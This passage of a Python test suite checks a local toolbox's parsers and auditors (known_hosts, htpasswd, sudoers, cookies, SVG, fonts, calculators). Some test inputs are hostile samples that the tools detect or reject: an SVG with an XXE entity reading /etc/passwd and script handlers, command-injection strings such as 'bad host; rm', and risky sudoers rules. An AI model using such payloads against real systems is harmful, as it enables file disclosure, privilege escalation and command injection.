    kh = f"pi,10.0.0.2 ssh-ed25519 {ed}\npi ssh-ed25519 {ed2}\nold ssh-rsa {rsa}\n|1|abc=|def= ssh-ed25519 {ed}\n@revoked bad ssh-ed25519 {ed}\nbroken x !!\n"
    out = go("known-hosts", data=kh)
    assert "5 keys: 4 with readable host names, 1 hashed" in out and "short (1024 bit)" in out and "revoked" in out
    assert "pi has two different ssh-ed25519 keys" in out and "not valid base64" in out and "HashKnownHosts" in out and "SHA256:" in out
    with pytest.raises(ToolError):
        go("known-hosts", data="# only a comment")

    name = b"Ego Sans"
    name_tbl = struct.pack(">HHH", 0, 1, 18) + struct.pack(">HHHHHH", 1, 0, 0, 1, len(name), 0) + name
    os2 = struct.pack(">HhH", 4, 0, 700) + struct.pack(">HH", 0, 2) + b"\0" * 20
    maxp = struct.pack(">IH", 0x5000, 42)
    tables = [(b"OS/2", os2), (b"maxp", maxp), (b"name", name_tbl)]
    off = 12 + 16 * len(tables)
    head, body = struct.pack(">4sHHHH", b"OTTO", len(tables), 0, 0, 0), b""
    for tag, data in tables:
        head += struct.pack(">4sIII", tag, 0, off + len(body), len(data))
        body += data
    f = tmp_path / "f.otf"
    f.write_bytes(head + body)
    out = go("font", path=str(f))
    assert "Ego Sans" in out and re.search(r"glyphs +42", out) and re.search(r"weight +700", out) and "restricted" in out and "CFF" not in out
    f.write_bytes(b"wOF2xxxx")
    with pytest.raises(ToolError):
        go("font", path=str(f))
    f.write_bytes(b"PK\x03\x04")
    with pytest.raises(ToolError):
        go("font", path=str(f))
    for bad in ("bad name!", "a;b"):
        with pytest.raises(ToolError):
            go("self-signed", names=bad, days="30", key="ec-p256")
    if shutil.which("openssl") and os.name != "nt":
        out = go("self-signed", names="srv.lan, 192.168.1.10", days="900", key="ec-p256")
        assert "DNS:srv.lan, IP:192.168.1.10" in out and "825 days" in out
        key = Path(re.search(r"key\s+(\S+key\.pem)", out).group(1))
        assert key.stat().st_mode & 0o077 == 0
        shutil.rmtree(key.parent)


def test_tools_0_31(tmp_path):
    import gzip
    import zlib
    from base64 import b64encode

    from ego.tools.machine import _journal_summary

    out = go("interest", mode="loan", amount="10000000", rate="6.5", years="20", monthly="0")
    assert "74,557.31" in out and "17,893,755" in out and "year 20" in out and "…" in out
    assert "7,764,114" in go("interest", mode="savings", amount="0", rate="5", years="10", monthly="50000")
    assert "1,000.00" in go("interest", mode="loan", amount="12000", rate="0", years="1", monthly="")
    for bad in (("loan", "-5", "5", "1"), ("loan", "100", "5", "0"), ("loan", "0", "5", "1")):
        with pytest.raises(ToolError):
            go("interest", mode=bad[0], amount=bad[1], rate=bad[2], years=bad[3], monthly="0")
    assert '"a": 1' in go("decompress", data=b64encode(gzip.compress(b'{"a":1}')).decode()) and "gzip:" in go("decompress", data=b64encode(gzip.compress(b"x")).decode())
    raw = zlib.compressobj(wbits=-15)
    saml = b64encode(raw.compress(b"<samlp:AuthnRequest/>") + raw.flush()).decode()
    assert "raw deflate" in go("decompress", data=saml.replace("+", "%2B")) and "AuthnRequest" in go("decompress", data=saml)
    assert "zlib" in go("decompress", data=zlib.compress(b"hello").hex())
    for bad in ("!!!", b64encode(b"plain").decode()):
        with pytest.raises(ToolError):
            go("decompress", data=bad)
    cmd = ("curl 'https://api.x.org/v1/items?q=1' -X POST -H 'Authorization: Bearer abc' -H 'Content-Type: application/json' "
           "--data-raw '{\"name\":\"ego\"}' --compressed -k")
    out = go("curl-convert", data=cmd)
    assert "requests.request(" in out and "'POST'" in out and "json={'name': 'ego'}" in out and "verify=False" in out and "fetch(" in out
    assert "login data" in out and "certificate checks" in out
    out = go("curl-convert", data="curl -G https://a.org/s -d q=ego -u me:pw -L")
    assert "https://a.org/s?q=ego" in out and "'GET'" in out and "auth=('me', 'pw')" in out and "Basic bWU6cHc=" in out
    assert "files={'f': open('a.txt'" in go("curl-convert", data="curl -F f=@a.txt https://u.org")
    for bad in ("wget x", "curl -s", "curl 'unclosed"):
        with pytest.raises(ToolError):
            go("curl-convert", data=bad)
    ht = ("admin:$2y$05$abcdefghijklmnopqrstuuVkXrMUnhcGeEdc.F1.zW1WxV9V6Ld6\nbob:$apr1$x$y\ncarl:{SHA}abc=\nold:abCDEfgh12345\n"
          "eve:hunter2\nok:$2y$12$xxx\nbob:$2y$12$yyy\nbroken\n")
    out = go("htpasswd", data=ht)
    assert "7 users, 5 to redo" in out and "bcrypt cost 5" in out and "apr1" in out and "SHA-1" in out and "DES" in out and "plain text" in out
    assert "bob is listed 2 times" in out and "not user:hash" in out and "hunter2" not in out
    f = tmp_path / ".htpasswd"
    f.write_text("a:$2y$12$xx\n")
    f.chmod(0o644)
    out = go("htpasswd", data=str(f))
    assert "1 users, 0 to redo" in out and ("readable by every user" in out or os.name == "nt")
    with pytest.raises(ToolError):
        go("htpasswd", data="# empty")
    lines = [json.dumps({"_SYSTEMD_UNIT": "a.service", "MESSAGE": "boom", "PRIORITY": "3"}),
             json.dumps({"_SYSTEMD_UNIT": "a.service", "MESSAGE": [104, 105], "PRIORITY": "2"}),
             json.dumps({"SYSLOG_IDENTIFIER": "kernel", "MESSAGE": "x", "PRIORITY": "3"}), "not json"]
    out = _journal_summary(lines)
    assert "3 error messages from 2 sources" in out and "1 critical" in out and "critical  hi" in out
    assert _journal_summary([]) == "No errors in this period"


def test_tools_0_32(tmp_path):
    import base64
    import hashlib
    import hmac
    import struct

    from ego.tools.security import _fingerprint_hosts, _known_keys

    out = go("workdays", start="2026-12-18", end="+5", holidays="Hungary", extra="")
    assert "2026-12-29 (Tuesday)" in out and "2026-12-24, 2026-12-25" in out
    assert "2026-12-25" in go("workdays", start="2026-12-18", end="+5", holidays="none", extra="")
    assert "2026-04-02" in go("workdays", start="2026-04-07", end="-1", holidays="Hungary", extra="")
    out = go("workdays", start="2026-05-01", end="2026-05-31", holidays="Hungary", extra="2026-05-04")
    assert re.search(r"working days +18", out) and "2026-05-25" in out and "2026-05-04" in out
    for bad in (("x", "+1"), ("2026-01-01", "+9999")):
        with pytest.raises(ToolError):
            go("workdays", start=bad[0], end=bad[1], holidays="none", extra="")
    out = go("similarity", a="Kovács Botond", b="kovacs botond")
    assert "3 changes" in out and "0 changes (100% same)" in out and "1.000" in out
    assert "0.961" in go("similarity", a="MARTHA", b="MARHTA")
    with pytest.raises(ToolError):
        go("similarity", a="", b="x")
    iso = bytearray(32768 + 2048 * 4)
    pvd = bytearray(2048)
    pvd[0], pvd[1:6] = 1, b"CD001"
    pvd[40:72] = b"EGO_TEST".ljust(32)
    pvd[80:84], pvd[128:130] = struct.pack("<I", 30), struct.pack("<H", 2048)
    pvd[813:830] = b"2026120112000000\0"
    br = bytearray(2048)
    br[0], br[1:6], br[7:30] = 0, b"CD001", b"EL TORITO SPECIFICATION"
    br[71:75] = struct.pack("<I", 20)
    term = bytearray(2048)
    term[0], term[1:6] = 255, b"CD001"
    iso[32768:32768 + 6144] = pvd + br + term
    cat = bytearray(2048)
    cat[0], cat[1] = 1, 0
    cat[64], cat[65] = 0x91, 0xEF
    iso += cat
    iso[510:512] = b"\x55\xaa"
    f = tmp_path / "t.iso"
    f.write_bytes(bytes(iso))
    out = go("iso-image", path=str(f))
    assert "EGO_TEST" in out and "BIOS + UEFI" in out and "2026-12-01 12:00" in out and "yes (can be" in out and "incomplete" in out
    f.write_bytes(b"\0" * 40000)
    with pytest.raises(ToolError):
        go("iso-image", path=str(f))

    def blob(kind, *fields):
        def s(b):
            return struct.pack(">I", len(b)) + b
        return s(kind.encode()) + b"".join(s(x) for x in fields)

    ed = blob("ssh-ed25519", b"k" * 32)
    salt = b"saltsaltsaltsaltsalt"
    hashed = "|1|" + base64.b64encode(salt).decode() + "|" + base64.b64encode(hmac.new(salt, b"[h.lan]:2222", hashlib.sha1).digest()).decode()
    kh = f"h.lan,10.0.0.9 ssh-ed25519 {base64.b64encode(ed).decode()}\n{hashed} ssh-ed25519 {base64.b64encode(ed).decode()}\n"
    fp = "SHA256:" + base64.b64encode(hashlib.sha256(ed).digest()).decode().rstrip("=")
    assert _known_keys(kh, "h.lan", 22) == {"ssh-ed25519": fp} and _known_keys(kh, "h.lan", 2222) == {"ssh-ed25519": fp}
    assert _known_keys(kh, "other", 22) == {} and _fingerprint_hosts(kh)[fp] == ["h.lan", "10.0.0.9", "(hashed name)"]
    sd = ("Defaults env_keep += \"LD_PRELOAD\"\nDefaults !use_pty\nroot ALL=(ALL:ALL) ALL\n%wheel ALL=(ALL) NOPASSWD: ALL\n"
          "bob ALL=(root) NOPASSWD: /usr/bin/vim /etc/hosts, /usr/bin/systemctl restart nginx\nann ALL=(ALL) /bin/cat /var/log/*\n"
          "cid ALL=(ALL) reboot\ndan ALL=(ALL) /usr/bin/id, \\\n  /usr/bin/less /var/log/x\n")
    out = go("sudoers", data=sd)
    assert "LD_PRELOAD" in out and "!use_pty" in out and "WITHOUT a password" in out and "vim can open a root shell" in out
    assert "systemctl can open" in out and "wildcard" in out and "not a full path" in out and "less can open" in out
    assert out.index("high") < out.index("medium") < out.index("info")
    assert "nothing risky" in go("sudoers", data="bob ALL=(root) /usr/bin/id\n")


def test_tools_0_33(tmp_path):
    from ego.tools.machine import _nvidia_rows

    out = go("msgpack", data="82a161c3a162920102")
    assert json.loads(out.rsplit("\n\n", 1)[0]) == {"a": True, "b": [1, 2]} and "one item" in out
    assert "2020-09-13T12:26:40Z" in go("msgpack", data="d6ff5f5e1000")
    assert "a stream of 2 items" in go("msgpack", data="01c0") and "h'0001'" in go("msgpack", data="c4020001")
    assert "-8589934592" in go("msgpack", data="d3fffffffe00000000")
    for bad in ("c1", "9201", "zz!"):
        with pytest.raises(ToolError):
            go("msgpack", data=bad)
    out = go("set-cookie", data="Set-Cookie: sessionid=abc; Path=/; SameSite=None\n"
             "set-cookie: __Host-x=1; Secure; Path=/app; HttpOnly; SameSite=Lax\n"
             "pref=dark; Secure; HttpOnly; SameSite=Strict; Max-Age=99999999; Domain=example.com\n")
    assert "3 cookies, 6 findings" in out and "without Secure: browsers drop it" in out and "__Host- needs" in out and "400 days" in out
    assert "All cookies" in go("set-cookie", data="id=1; Secure; HttpOnly; SameSite=Lax; Max-Age=3600")
    with pytest.raises(ToolError):
        go("set-cookie", data="nothing here")
    f = tmp_path / "x.svg"
    f.write_text('<svg onload="a()">\n<script>b()</script>\n<!ENTITY x SYSTEM "file:///etc/passwd">\n<image href="https://t/p.png"/>\n</svg>\n')
    out = go("svg-audit", data=str(f))
    assert "4 findings, 3 high" in out and "XXE" in out and "remote" in out and out.index("high") < out.index("medium")
    assert "Nothing risky" in go("svg-audit", data='<svg><rect width="1"/></svg>')
    with pytest.raises(ToolError):
        go("svg-audit", data="<html></html>")
    out = _nvidia_rows("RTX, 600.1, 55.3, 14, 4000, 8000, 19.75, [N/A], [N/A], P8\n", "12, /usr/bin/python3, 4000\n9, /x/y, 7\n")
    assert "55 °C" in out and "4000 / 8000 MiB (50%)" in out and "20 W" in out and "P8 (idle)" in out and out.index("python3") < out.index("7 MiB")
    out = go("power-cost", devices="Pi 5W\nserver 45 W 24h\nTV 90W 3h", price="70", hours="24")
    assert "37,559" in out and "server is 73%" in out and "3,066" in out
    assert "total" not in go("power-cost", devices="lamp 1 kW 1h", price="100", hours="24")
    for bad in ({"devices": "lamp", "price": "70", "hours": "24"}, {"devices": "x 5W 30h", "price": "70", "hours": "24"}):
        with pytest.raises(ToolError):
            go("power-cost", **bad)


def test_tools_0_34():
    out = go("sky", place="51.48, 0", day="2026-12-21", zone="UTC")
    assert "sunrise            08:03" in out and "sunset             15:52" in out and "94% lit" in out and "Bright moon" in out
    assert "midnight sun" in go("sky", place="78.2, 15.6", day="2026-06-21", zone="UTC")
    assert "polar night" in go("sky", place="78.2, 15.6", day="2026-12-21", zone="UTC")
    for bad in ({"place": "here"}, {"place": "95, 0"}, {"place": "1, 1", "day": "tomorrow"}):
        with pytest.raises(ToolError):
            go("sky", **bad)
    out = go("contrast", fg="#777777", bg="#ffffff")
    assert out.startswith("4.48:1") and "AA body text" in out and "FAIL" in out and "#747474" in out
    assert "21.00:1" in go("contrast", fg="#000", bg="#fff") and "Nearest" not in go("contrast", fg="#000", bg="#fff")
    out = go("pace", distance="10 km", time="50:00", pace="")
    assert "5:00 /km" in out and "12.00 km/h" in out and "marathon       3:50:01" in out
    assert "1:45:29" in go("pace", distance="half", time="", pace="5:00")
    assert "3.11 mi" in go("pace", distance="5000 m", time="25:00", pace="")
    for bad in ({"distance": "far", "time": "1:00"}, {"distance": "5 km", "time": "", "pace": ""}, {"distance": "5 km", "time": "a:b"}):
        with pytest.raises(ToolError):
            go("pace", **bad)
    out = go("markdown-toc", data="# Title\n## Install & run\n```\n# not a heading\n```\n## Install & run\n### [Link](x) `code`\n#### deep", depth="3")
    assert out.splitlines() == ["- [Title](#title)", "  - [Install & run](#install--run)", "  - [Install & run](#install--run-1)", "    - [Link code](#link-code)"]
    with pytest.raises(ToolError):
        go("markdown-toc", data="no headings", depth="3")
    assert "swap used" in go("swap")


def test_tools_0_35(tmp_path):
    g = tmp_path / "t.gpx"
    g.write_bytes(b'<gpx xmlns="http://www.topografix.com/GPX/1/1"><trk><trkseg>'
                  b'<trkpt lat="47" lon="19"><ele>100</ele><time>2026-12-01T10:00:00Z</time></trkpt>'
                  b'<trkpt lat="47.009" lon="19"><ele>101</ele><time>2026-12-01T10:05:00Z</time></trkpt>'
                  b'<trkpt lat="47.018" lon="19"><ele>110</ele><time>2026-12-01T10:06:00Z</time></trkpt>'
                  b'</trkseg></trk></gpx>')
    out = go("gpx", path=str(g))
    assert "distance      2.00 km" in out and "climb         10 m" in out and "duration      0:06:00" in out and "moving time   0:01:00" in out
    (tmp_path / "e.gpx").write_bytes(b"<gpx></gpx>")
    with pytest.raises(ToolError):
        go("gpx", path=str(tmp_path / "e.gpx"))
    v = tmp_path / "c.vcf"
    v.write_bytes(b"BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Anna Kiss\r\nTEL:+36 30 123 4567\r\nEND:VCARD\r\n"
                  b"BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Bea\r\nTEL:06301234567\r\nEMAIL:b@x.hu\r\nEND:VCARD\r\n"
                  b"BEGIN:VCARD\r\nVERSION:4.0\r\nEMAIL:B@X.hu\r\nEND:VCARD\r\n")
    out = go("vcard", path=str(v))
    assert "contacts        3" in out and "no name         1" in out and "Anna Kiss, Bea" in out and "(no name #3), Bea" in out
    out = go("subtitles", data="1\n00:00:01,000 --> 00:00:02,500\nHello\n\n7\n00:00:00,300 --> 00:00:01,000\nHi\n", offset="-500ms", rate="keep")
    assert out.startswith("1\n00:00:00,500 --> 00:00:02,000\nHello\n\n2\n00:00:00,000 --> 00:00:00,500") and "1 timestamps went below zero" in out
    assert "00:01:02.300 --> 00:01:03.300" in go("subtitles", data="WEBVTT\n\n00:00:00.000 --> 00:00:01.000\nx", offset="+1:02.3", rate="keep")
    assert "00:00:26,042" in go("subtitles", data="1\n00:00:25,000 --> 00:00:26,000\nx", offset="0", rate="25 → 24")
    for bad in ({"data": "no cues", "offset": "0"}, {"data": "1\n00:00:01,000 --> 00:00:02,000\nx", "offset": "soon"}):
        with pytest.raises(ToolError):
            go("subtitles", rate="keep", **bad)
    log = tmp_path / "access.log"
    log.write_bytes(b'1.2.3.4 - - [04/Dec/2026:10:01:02 +0100] "GET /a?x=1 HTTP/1.1" 200 512 "-" "Mozilla/5.0"\n'
                    b'9.9.9.9 - - [04/Dec/2026:11:00:00 +0100] "GET /.env HTTP/1.1" 404 0 "-" "zgrab/0.x"\nnoise\n')
    out = go("access-log", path=str(log))
    assert out.startswith("2 requests from 2 addresses") and "1 lines skipped" in out and "zgrab/0.x" in out and "9.9.9.9  1" in out
    with pytest.raises(ToolError):
        go("access-log", path=str(tmp_path / "e.gpx"))
    if os.name != "nt":
        assert "deleted" in go("deleted-open")


def test_debris_finds_broken_links_and_empty_folders(tmp_path):
    (tmp_path / "a" / "empty").mkdir(parents=True)
    (tmp_path / "a" / "file.txt").write_text("x")
    try:
        (tmp_path / "a" / "dead").symlink_to(tmp_path / "missing")
    except OSError:
        pytest.skip("no symlinks here")
    out = go("debris", folder=str(tmp_path))
    assert "Broken links (1)" in out and "Empty folders (1)" in out
    with pytest.raises(ToolError):
        go("debris", folder=str(tmp_path / "nope"))


def test_git_heavy_lists_deleted_files(tmp_path):
    import shutil
    import subprocess
    if not shutil.which("git"):
        pytest.skip("git is not installed")
    g = ["git", "-C", str(tmp_path), "-c", "user.name=t", "-c", "user.email=t@t"]
    subprocess.run([*g, "init", "-q"], check=True)
    (tmp_path / "big.bin").write_bytes(b"x" * 50_000)
    subprocess.run([*g, "add", "."], check=True)
    subprocess.run([*g, "commit", "-qm", "a"], check=True)
    subprocess.run([*g, "rm", "-q", "big.bin"], check=True)
    subprocess.run([*g, "commit", "-qm", "b"], check=True)
    assert "big.bin  gone from HEAD" in go("git-heavy", folder=str(tmp_path), top="5")
    with pytest.raises(ToolError):
        go("git-heavy", folder=str(tmp_path), top="0")


def test_password_reuse(tmp_path):
    f = tmp_path / "export.csv"
    f.write_text("name,url,username,password\nA,https://a,bob,same-pass\nB,https://b,bob,same-pass\nC,https://c,bob,other-long-pass\n")
    out = go("password-reuse", export=str(f))
    assert "same password on 2 accounts" in out and "A (bob)" in out and "same-pass" not in out
    f.write_text("a,b\n1,2\n")
    with pytest.raises(ToolError):
        go("password-reuse", export=str(f))


def test_plugins_load_run_and_report_errors(tmp_path):
    import sys
    good = tmp_path / "echo"
    good.mkdir()
    (good / "main.py").write_text("import json, os, sys\nv = json.load(sys.stdin)\n"
                                  "if not v['word']: sys.exit('Missing: word')\nprint(v['word'].upper(), os.environ['EGO_WORD'])\n")
    (good / "ego-plugin.json").write_text(json.dumps({
        "id": "test-echo", "codename": "testecho", "name": "Echo", "category": "text", "summary": "s",
        "run": [sys.executable, "main.py"], "fields": [{"name": "word", "label": "Word"}]}))
    bad = tmp_path / "bad"
    bad.mkdir()
    (bad / "ego-plugin.json").write_text(json.dumps({"id": "x", "codename": "fingerprint", "name": "x", "category": "text", "run": "x"}))
    load_plugins(tmp_path)
    try:
        t = TOOLS["test-echo"]
        assert t.plugin == "echo" and run(t, {"word": "hi"}) == "HI hi"
        with pytest.raises(ToolError, match="Missing: word"):
            run(t, {"word": ""})
        assert any("bad:" in e and "fingerprint" in e for e in PLUGIN_ERRORS)
    finally:
        TOOLS.pop("test-echo", None)


def test_sandbox_command_hides_home_and_network(tmp_path):
    from ego import sandbox
    plugins = tmp_path / "plugins"
    plugins.mkdir()
    cmd = sandbox.command(["run", "mask", "data=hi"], tmp_path / "w", plugins)
    assert cmd[0] == "bwrap" and cmd[-3:] == ["run", "mask", "data=hi"]
    assert ["--tmpfs", str(Path.home())] == cmd[cmd.index("--tmpfs", cmd.index("/tmp")):][:2]
    assert "--unshare-all" in cmd and "--new-session" in cmd
    assert ["--ro-bind", str(plugins), str(tmp_path / "w" / "plugins")] == cmd[cmd.index(str(plugins)) - 1:][:3]
    assert ["--setenv", "EGO_OUTPUT", str(tmp_path / "w" / "output")] == cmd[cmd.index("EGO_OUTPUT") - 1:][:3]


def test_sandbox_runs_a_tool():
    import shutil
    import subprocess
    import sys
    if not sys.platform.startswith("linux") or not shutil.which("bwrap") or \
            subprocess.run(["bwrap", "--ro-bind", "/", "/", "--unshare-all", "true"], capture_output=True).returncode:
        pytest.skip("bubblewrap cannot run here")
    r = subprocess.run([sys.executable, "-m", "ego", "--sandbox", "run", "mask", "data=hi"], capture_output=True, text=True, timeout=60)
    assert r.returncode == 0 and r.stdout.strip() == "aGk="


def test_css_colors():
    out = go("css-colors", css="a{color:#fff;background:#FEFEFE} b{color:rgb(255,0,0);border:1px solid #f00}", distance="4")
    assert "#ff0000  2" in out and "#ffffff  #fefefe" in out
    with pytest.raises(ToolError):
        go("css-colors", css="a{color:red}", distance="4")


def test_epub(tmp_path):
    import zipfile
    book = tmp_path / "b.epub"
    with zipfile.ZipFile(book, "w") as z:
        z.writestr("META-INF/container.xml", '<container><rootfiles><rootfile full-path="o/c.opf"/></rootfiles></container>')
        z.writestr("o/c.opf", '<package xmlns="http://www.idpf.org/2007/opf" version="3.0"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/">'
                              '<dc:title>T</dc:title><dc:creator>Ada</dc:creator></metadata><manifest><item id="a" href="a.xhtml"/></manifest>'
                              '<spine><itemref idref="a"/></spine></package>')
        z.writestr("o/a.xhtml", "<p>one two three</p>")
    out = go("epub", book=str(book))
    assert "Ada" in out and "words             3" in out and "DRM / encryption  no" in out
    (tmp_path / "x.epub").write_text("nope")
    with pytest.raises(ToolError):
        go("epub", book=str(tmp_path / "x.epub"))


def test_git_branches(tmp_path):
    import shutil
    import subprocess
    if not shutil.which("git"):
        pytest.skip("git is not installed")
    g = ["git", "-C", str(tmp_path), "-c", "user.name=t", "-c", "user.email=t@t"]
    subprocess.run([*g, "init", "-q", "-b", "main"], check=True)
    subprocess.run([*g, "commit", "-q", "--allow-empty", "-m", "a"], check=True)
    subprocess.run([*g, "branch", "old"], check=True)
    out = go("git-branches", folder=str(tmp_path), days="90")
    assert "2 branches, 2 merged" in out and "old" in out
    with pytest.raises(ToolError):
        go("git-branches", folder=str(tmp_path), days="0")


def test_ntp_rejects_bad_server():
    with pytest.raises(ToolError):
        go("ntp", server="bad host; rm")


def test_logins_runs_where_last_exists():
    import shutil
    if not shutil.which("last"):
        pytest.skip("no last command")
    try:
        out = go("logins", count="50")
    except ToolError as e:
        pytest.skip(str(e))
    assert "sessions" in out or out == "No logins recorded"


def test_json_lines():
    out = go("json-lines", data='{"a":1,"b":"x"}\n{"a":"2"}\nnope\n')
    assert "broken  1" in out and "Keys with mixed types: a" in out
    with pytest.raises(ToolError):
        go("json-lines", data="  ")


def test_transliterate():
    assert go("transliterate", data="Москва Αθήνα Жуков", accents="remove") == "Moskva Athina Zhukov"
    assert go("transliterate", data="Árvíztűrő", accents="keep") == "Árvíztűrő"
    with pytest.raises(ToolError):
        go("transliterate", data="", accents="keep")


def test_float_bits():
    out = go("float", number="0.1")
    assert "3dcccccd" in out and "3fb999999999999a" in out and "+5.55e-18" in out
    assert "1.0 (exact)" in go("float", number="0x3f800000")
    with pytest.raises(ToolError):
        go("float", number="abc")


def test_systemd_unit():
    out = go("systemd-unit", name="park", command="/usr/bin/park", user="bob", folder="", restart="on-failure", hardening="strict", scope="system")
    assert "ExecStart=/usr/bin/park" in out and "User=bob" in out and "ProtectSystem=strict" in out and "sudo systemctl enable --now park" in out
    with pytest.raises(ToolError):
        go("systemd-unit", name="park", command="park", user="", folder="", restart="no", hardening="none", scope="user")


def test_package_history_runs_or_explains():
    try:
        out = go("package-history", days="30", show="everything")
    except ToolError as e:
        assert "pacman or dpkg" in str(e)
    else:
        assert out.startswith("Since ")


def test_html_text():
    out = go("html-text", data='<style>x{}</style><script>bad()</script><h1>Title</h1><p>Hi <a href="https://a.b/x">there</a> &amp; you</p><ul><li>one</li></ul>')
    assert "# Title" in out and "Hi there [1] & you" in out and "- one" in out and "[1] https://a.b/x" in out and "bad()" not in out
    with pytest.raises(ToolError):
        go("html-text", data=" ")


def test_reverse_proxy():
    caddy = go("reverse-proxy", domain="app.example.com", upstream="127.0.0.1:8080", server="caddy", websockets="yes", max_body="50")
    assert caddy.startswith("app.example.com {") and "reverse_proxy 127.0.0.1:8080" in caddy
    nginx = go("reverse-proxy", domain="app.example.com", upstream="127.0.0.1:8080", server="nginx", websockets="yes", max_body="50")
    assert "proxy_pass http://127.0.0.1:8080;" in nginx and "Upgrade $http_upgrade" in nginx and "client_max_body_size 50m;" in nginx
    with pytest.raises(ToolError):
        go("reverse-proxy", domain="app.example.com", upstream="8080; evil", server="nginx", websockets="no", max_body="50")


def test_image_folder(tmp_path):
    from PIL import Image
    Image.new("RGB", (3000, 100)).save(tmp_path / "wide.png")
    Image.new("RGB", (10, 10)).save(tmp_path / "small.jpg")
    (tmp_path / "broken.png").write_text("x")
    out = go("image-folder", folder=str(tmp_path), max_px="2560")
    assert "images               2" in out and "3000×100" in out and "broken.png" in out
    with pytest.raises(ToolError):
        go("image-folder", folder=str(tmp_path), max_px="1")


def test_dns_race_and_mail_transport_reject_bad_input():
    with pytest.raises(ToolError):
        go("dns-race", domain="bad domain", extra="")
    with pytest.raises(ToolError):
        go("dns-race", domain="example.com", extra="not-an-ip")
    with pytest.raises(ToolError):
        go("mail-transport", domain="bad domain")


def test_split_bill():
    out = go("split-bill", total="100", people="Ann, Bob, Cid", tip="0", unit="0.01")
    assert "33.34" in out and out.count("33.33") == 2 and "1 of them" in out
    out = go("split-bill", total="9990", people="4", tip="10", unit="5")
    assert "10990" in out and "2750" in out
    with pytest.raises(ToolError):
        go("split-bill", total="abc", people="2", tip="0", unit="1")


def test_text_template():
    out = go("text-template", data="Hi {{ name }}, {{x}}!", values="name=Bob\nextra=1")
    assert out.startswith("Hi Bob, {{x}}!") and "Not filled: x" in out and "Unused values: extra" in out


def test_uuencode_round_trip():
    enc = go("uuencode", data="Cat", mode="encode", name="a.txt")
    assert enc.splitlines()[0] == "begin 644 a.txt" and "#0V%T" in enc and enc.endswith("end")
    assert go("uuencode", data=enc, mode="decode", name="").endswith("Cat")
    with pytest.raises(ToolError):
        go("uuencode", data="begin 644 x\nend", mode="decode", name="")


def test_kernel_modules_runs_or_explains():
    try:
        out = go("kernel-modules", sort="size")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert "loaded" in out or "No loadable" in out


def test_scripts(tmp_path):
    (tmp_path / "a.sh").write_bytes(b"#!/bin/sh\r\necho hi\r\n")
    (tmp_path / "ok.py").write_bytes(b"#!/usr/bin/env python3\nprint(1)\n")
    (tmp_path / "ok.py").chmod(0o755)
    out = go("scripts", folder=str(tmp_path))
    assert out.startswith("scripts        2\nwith findings  1")
    assert "CRLF line endings" in out and "no set -e" in out and "ok.py" not in out


def test_timecode():
    assert "00:01:00;02" in go("timecode", value="1800", source="frames", fps="29.97 DF")
    assert "frames      1800" in go("timecode", value="00:01:00;02", source="timecode", fps="29.97 DF")
    out = go("timecode", value="01:00:00:00", source="timecode", fps="25")
    assert "90000" in out and "3600.000" in out
    with pytest.raises(ToolError):
        go("timecode", value="00:01:00;00", source="timecode", fps="29.97 DF")


def test_base45_rfc_vectors():
    assert go("base45", data="AB", mode="encode") == "BB8"
    assert go("base45", data="Hello!!", mode="encode") == "%69 VD92EX0"
    assert go("base45", data="QED8WEX0", mode="decode") == "ietf!"
    with pytest.raises(ToolError):
        go("base45", data="GGW", mode="decode")


def test_acronyms():
    out = go("acronyms", data="The Domain Name System (DNS) is old.\nDNS and TLS matter. TLS again, also APIs.")
    assert "Domain Name System" in out and "never explained  2" in out and "API" in out


def test_mtu():
    out = go("mtu", mtu="1500", layers="pppoe, wireguard")
    assert "inner MTU                            1432" in out and "1392" in out
    with pytest.raises(ToolError):
        go("mtu", mtu="1500", layers="nope")


def test_open_files_runs_or_explains():
    try:
        out = go("open-files", show="top 30")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert "system limit" in out


def test_trip_cost():
    out = go("trip-cost", distance="100", consumption="6", price="600", people="2", trip="return", extra="1000")
    assert "uses            12.00" in out and "total           8200.00" in out and "per person      4100.00" in out
    with pytest.raises(ToolError):
        go("trip-cost", distance="x", consumption="6", price="1", people="1", trip="one way", extra="0")


def test_markdown_table():
    out = go("markdown-table", data="name|qty\n-|-:\napple|3\nbanana|12", numbers="keep alignment")
    assert out.splitlines() == ["| name   | qty |", "| ------ | --: |", "| apple  |   3 |", "| banana |  12 |"]
    assert "| b   |  22 |" in go("markdown-table", data="a\t1\nb\t22", numbers="align right")
    with pytest.raises(ToolError):
        go("markdown-table", data="just text", numbers="keep alignment")


def test_bdp():
    out = go("bdp", bandwidth="100", rtt="100", loss="1")
    assert "1.2 MB" in out and "5.2 Mbit/s" in out and any(ln.startswith("one connection") and ln.endswith(" 1.4 Mbit/s") for ln in out.splitlines())
    with pytest.raises(ToolError):
        go("bdp", bandwidth="0", rtt="10", loss="0")


def test_portability(tmp_path):
    (tmp_path / "Readme.md").write_bytes(b"")
    (tmp_path / "README.md").write_bytes(b"")
    (tmp_path / "con.txt").write_bytes(b"")
    (tmp_path / "ok.txt").write_bytes(b"")
    out = go("portability", folder=str(tmp_path))
    if os.name != "nt":
        (tmp_path / "a:b?.txt").write_bytes(b"")
        out = go("portability", folder=str(tmp_path))
        assert "forbidden on Windows: : ?" in out and "differs only in case" in out
    assert "reserved name on Windows" in out and "ok.txt" not in out


def test_stuck_processes_runs_or_explains():
    try:
        out = go("stuck-processes", show="zombies and stuck")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert out.startswith("No zombies") or "state" in out


def test_unit_price():
    out = go("unit-price", data="Milk small; 299; 500 ml\nMilk big; 549; 1 l\nRice; 1.200 Ft; 2 kg\nnonsense")
    assert "Per l" in out and "Per kg" in out and "cheapest" in out and "+9%" in out and "Could not read: nonsense" in out
    with pytest.raises(ToolError):
        go("unit-price", data="nothing here")


def test_bencode():
    out = go("bencode", data="d4:spaml1:a1:be3:numi42ee", input="text")
    assert '"spam": [' in out and '"num": 42' in out
    assert "<3 bytes" in go("bencode", data="333a3a" + "ff0102", input="hex")
    with pytest.raises(ToolError):
        go("bencode", data="d4:spam", input="text")


def test_redact():
    log = ("user bob@example.com from 192.168.1.10 mac aa:bb:cc:dd:ee:ff\n"
           "again bob@example.com, password=hunter22 card 4111 1111 1111 1111\n"
           "iban HU42117730161111101800000000 ipv6 2001:db8::1 path /home/bob/x at 12:30:45 tel +36 30 123 4567")
    out = go("redact", data=log, style="numbered labels")
